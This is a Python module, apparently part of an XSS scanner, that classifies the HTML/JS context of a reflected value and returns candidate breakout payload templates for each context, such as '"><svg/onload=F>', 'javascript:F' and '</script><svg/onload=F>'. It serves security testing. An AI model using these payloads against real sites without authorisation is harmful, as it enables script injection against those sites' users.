"""Output-context analysis for reflected input (pure functions, no network).

Given an HTML response and the index of a reflected value, decide which parser
context the value sits in (text, attribute, URL attribute, event handler,
script string, raw text, comment, ...) and which candidate breakouts apply.

This is a bounded HTML/JS scanner, not a full browser parser. It is used only to
choose candidate payloads. The browser validator makes the execution decision.
Known approximations are listed in docs/XSS_RESEARCH.md.
"""
from __future__ import annotations

import re
from dataclasses import dataclass
from typing import Dict, List, Optional, Tuple

RAW_TEXT_TAGS = frozenset({"script", "style"})
RCDATA_TAGS = frozenset({"textarea", "title"})
URL_ATTRS = frozenset({"href", "src", "action", "formaction", "data", "xlink:href", "poster"})
SPECIAL_CHARS = "\"'<>`"
_TAG_START = re.compile(r"<(/?)([A-Za-z][A-Za-z0-9:-]*)")
_NAME = re.compile(r"[^\s\"'>/=]+")
_WS_SLASH = re.compile(r"[\s/]*")
_EQ = re.compile(r"\s*=\s*")
_UNQUOTED = re.compile(r"[^\s\"'=<>`]*")
_NON_JS_TYPES = ("json", "template", "text/", "html", "x-", "ld+json")


@dataclass(frozen=True)
class Context:
    kind: str                 # see CONTEXT_KINDS
    tag: str = ""
    attr: str = ""
    raw_type: str = ""        # script type attribute when the script is not JavaScript


CONTEXT_KINDS = (
    "html_text", "attr_dq", "attr_sq", "attr_uq", "attr_url", "attr_event", "attr_name",
    "script_dq", "script_sq", "script_tpl", "script_code", "script_data", "style", "rcdata", "comment",
)


def _value_context(tag: str, name: str, quote: str) -> Context:
    if name.startswith("on"):
        return Context("attr_event", tag, name)
    if name in URL_ATTRS:
        return Context("attr_url", tag, name)
    if quote == '"':
        return Context("attr_dq", tag, name)
    if quote == "'":
        return Context("attr_sq", tag, name)
    return Context("attr_uq", tag, name)


def _scan_tag(s: str, pos: int, tag: str) -> Tuple[Optional[int], Optional[Context], Dict[str, str]]:
    """Walk one open tag from ``pos``. ``s`` is the document prefix up to the index.

    Returns (position after '>' if the tag closed inside the prefix, else None;
             the context if the index is inside this tag; attributes seen so far).
    """
    attrs: Dict[str, str] = {}
    while True:
        pos = _WS_SLASH.match(s, pos).end()
        if pos >= len(s):
            return None, Context("attr_name", tag), attrs
        if s[pos] == ">":
            return pos + 1, None, attrs
        m = _NAME.match(s, pos)
        if not m:
            return None, Context("attr_name", tag), attrs
        name = m.group(0).lower()
        pos = m.end()
        eq = _EQ.match(s, pos)
        if not eq:
            if pos >= len(s):
                return None, Context("attr_name", tag, name), attrs
            attrs.setdefault(name, "")
            continue
        pos = eq.end()
        if pos >= len(s):
            return None, _value_context(tag, name, ""), attrs
        q = s[pos]
        if q in "\"'":
            close = s.find(q, pos + 1)
            if close == -1:
                return None, _value_context(tag, name, q), attrs
            attrs.setdefault(name, s[pos + 1:close])
            pos = close + 1
            continue
        m = _UNQUOTED.match(s, pos)
        if m.end() >= len(s):
            return None, _value_context(tag, name, ""), attrs
        attrs.setdefault(name, m.group(0))
        pos = m.end()


def _js_state(code: str) -> str:
    """Lexical state at the end of a script body: code | dq | sq | tpl."""
    state, i, n = "code", 0, len(code)
    while i < n:
        c = code[i]
        if state == "code":
            if c == '"':
                state = "dq"
            elif c == "'":
                state = "sq"
            elif c == "`":
                state = "tpl"
            elif code.startswith("//", i):
                nl = code.find("\n", i)
                if nl == -1:
                    break
                i = nl
            elif code.startswith("/*", i):
                end = code.find("*/", i + 2)
                if end == -1:
                    break
                i = end + 1
        else:
            if c == "\\":
                i += 2
                continue
            if (state == "dq" and c == '"') or (state == "sq" and c == "'") or (state == "tpl" and c == "`"):
                state = "code"
        i += 1
    return state


def _raw_text_context(name: str, attrs: Dict[str, str], body: str) -> Context:
    if name == "style":
        return Context("style", name)
    if name in RCDATA_TAGS:
        return Context("rcdata", name)
    raw_type = attrs.get("type", "").lower()
    if raw_type and any(t in raw_type for t in _NON_JS_TYPES):
        return Context("script_data", name, raw_type=raw_type)
    state = _js_state(body)
    return Context({"dq": "script_dq", "sq": "script_sq", "tpl": "script_tpl"}.get(state, "script_code"), name)


def context_at(doc: str, index: int) -> Context:
    """Return the parser context of ``doc[index]``."""
    s = doc[:index]
    n = len(s)
    i = 0
    while i < n:
        if s.startswith("<!--", i):
            end = s.find("-->", i + 4)
            if end == -1:
                return Context("comment")
            i = end + 3
            continue
        if s[i] != "<":
            i += 1
            continue
        m = _TAG_START.match(s, i)
        if not m:
            i += 1
            continue
        if m.group(1) == "/":
            end = s.find(">", m.end())
            if end == -1:
                return Context("attr_name", m.group(2).lower())
            i = end + 1
            continue
        name = m.group(2).lower()
        closed, ctx, attrs = _scan_tag(s, m.end(), name)
        if ctx is not None:
            return ctx
        if name in RAW_TEXT_TAGS or name in RCDATA_TAGS:
            close = re.compile(r"</%s\b" % re.escape(name), re.IGNORECASE).search(s, closed)
            if close is None:
                return _raw_text_context(name, attrs, s[closed:])
            i = s.find(">", close.end())
            if i == -1:
                return _raw_text_context(name, attrs, "")
            i += 1
            continue
        i = closed
    return Context("html_text")


def reflection_survival(doc: str, nonce: str) -> Dict[str, bool]:
    """Which special characters survive verbatim next to the nonce.

    The probe is built as ``nonce + c + nonce`` for each special ``c``. A character
    that is encoded or removed does not appear in that exact form.
    """
    return {c: f"{nonce}{c}{nonce}" in doc for c in SPECIAL_CHARS}


def probe_value(nonce: str) -> str:
    return "".join(f"{nonce}{c}{nonce}" for c in SPECIAL_CHARS)


def candidates_for(ctx: Context) -> List[str]:
    """Candidate payload templates for a context. ``F`` is replaced by the execution marker call.

    Every template uses only the marker call. It sets a flag in the page and makes no
    other request, read, or write.
    """
    kind = ctx.kind
    if kind == "html_text":
        return ["<svg/onload=F>", "<script>F</script>", "<img src=x onerror=F>", "<details/open/ontoggle=F>"]
    if kind == "attr_dq":
        return ['"><svg/onload=F>', '"onmouseover=F x="']
    if kind == "attr_sq":
        return ["'><svg/onload=F>", "'onmouseover=F x='"]
    if kind == "attr_uq":
        return [" ><svg/onload=F>", " onmouseover=F "]
    if kind == "attr_url":
        return ["javascript:F"]
    if kind == "attr_event":
        return ["F"]
    if kind == "attr_name":
        return [" x><svg/onload=F>"]
    if kind == "script_dq":
        return ['";F;//', "</script><svg/onload=F>"]
    if kind == "script_sq":
        return ["';F;//", "</script><svg/onload=F>"]
    if kind == "script_tpl":
        return ["${F}", "</script><svg/onload=F>"]
    if kind == "script_code":
        return ["F;", "</script><svg/onload=F>"]
    if kind == "script_data":
        return ["</script><svg/onload=F>"]
    if kind == "style":
        return ["</style><svg/onload=F>"]
    if kind == "rcdata":
        return [f"</{ctx.tag}><svg/onload=F>"]
    if kind == "comment":
        return ["--><svg/onload=F>"]
    return ["<svg/onload=F>"]
